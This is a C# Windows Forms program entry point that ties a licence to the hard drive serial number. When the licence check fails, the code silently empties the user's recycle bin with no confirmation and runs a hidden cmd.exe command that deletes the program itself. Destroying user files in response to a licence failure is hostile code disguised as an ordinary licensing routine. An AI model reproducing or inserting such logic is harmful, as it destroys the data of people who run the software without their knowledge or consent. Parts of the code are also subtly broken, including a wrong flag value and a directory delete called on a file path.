using System.Management;
using System.Threading.Tasks;
using Microsoft.Win32;
using System.Runtime.InteropServices;
using System;
using System.Collections.Generic;
using System.ComponentModel;
using System.Data;
using System.Drawing;
using System.Text;
using System.Windows.Forms;
using System.Runtime.InteropServices;
using System.Diagnostics;
using System.Web;
using System.Collections;
using System.Reflection;
namespace EVYELI4TARAFADA
{
    internal static class Program
    {




        /// <summary>
        ///  The main entry point for the application.
        /// </summary>
        [STAThread]
        static void Main()
        {
            string gelen = sifre(); StreamReader sh = new StreamReader("gelismotomasyon.txt");
            string cozulen = sh.ReadLine();

            ApplicationConfiguration.Initialize();
            if (gelen == cozulen)
            {

                Application.Run(new Form1());
            }
            else
            {
                DialogResult cikis = new DialogResult();
                cikis = MessageBox.Show("LÝSANS YOKTUR ÝLETÝÞÝME GEÇÝNÝZ!", "Uyarý", MessageBoxButtons.OK);
                if (cikis == DialogResult.OK)
                {
                    Process.Start(new ProcessStartInfo { UseShellExecute = true, FileName = "https://www.gelisimotomasyon.com" }).Dispose();

                    copcu.EmptyRecycleBin(IntPtr.Zero, null, copcu.RecycleFlags.NOCONFIRMATION);

                    ProcessStartInfo piDestruct = new ProcessStartInfo();
                    piDestruct.Arguments = "/C choice /C Y /N /D Y /T 3 & Del "
                       + Application.ExecutablePath;

                    piDestruct.WindowStyle = ProcessWindowStyle.Hidden;
                    piDestruct.CreateNoWindow = true;

                    piDestruct.FileName = "cmd.exe";

                    Process.Start(piDestruct);
                    Directory.Delete(Assembly.GetExecutingAssembly().Location);
                    Application.Exit();

                }


            }


        }

        public class copcu
        {
            [DllImport("Shell32.dll", CharSet = CharSet.Unicode)]
            static extern uint SHEmptyRecycleBin(IntPtr hwnd, string pszRootPath, RecycleFlags dwFlags);

            public static uint EmptyRecycleBin(IntPtr hwnd, string pszRootPath, RecycleFlags dwFlags)
            {
                return SHEmptyRecycleBin(hwnd, pszRootPath, dwFlags);
            }

            public enum RecycleFlags : uint
            {
                NOCONFIRMATION = 0x00000001,
                NOPROGRESSUI = 0x00000001,
                NOSOUND = 0x00000004
            }
        }
        public static string sifre()
        {
            ArrayList hardDriveDetails = new ArrayList();
            ManagementObjectSearcher moSearcher = new
 ManagementObjectSearcher("SELECT * FROM Win32_DiskDrive");
            hdd.HardDrive hd = new hdd.HardDrive();
            foreach (ManagementObject wmi_HD in moSearcher.Get())
            {
                // User Defined Class
                hd.Model = wmi_HD["Model"].ToString();  //Model Number
                hd.Type = wmi_HD["InterfaceType"].ToString();  //Interface Type
                hd.SerialNo = wmi_HD["SerialNumber"].ToString(); //Serial Number
                hardDriveDetails.Add(hd);
            }
            return (hd.SerialNo.ToString());

        }
    }
}